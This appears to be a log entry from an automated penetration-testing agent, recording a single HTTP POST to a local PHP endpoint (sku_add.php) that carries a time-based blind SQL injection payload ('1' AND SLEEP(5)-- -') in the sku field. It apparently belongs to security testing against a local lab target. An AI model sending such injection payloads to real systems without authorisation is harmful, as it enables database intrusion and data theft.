# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, observe response time \u003e5s for time-based blind SQLi","directly_call_identifier":"sqli_add_sleep_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=1' AND SLEEP(5)-- -\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

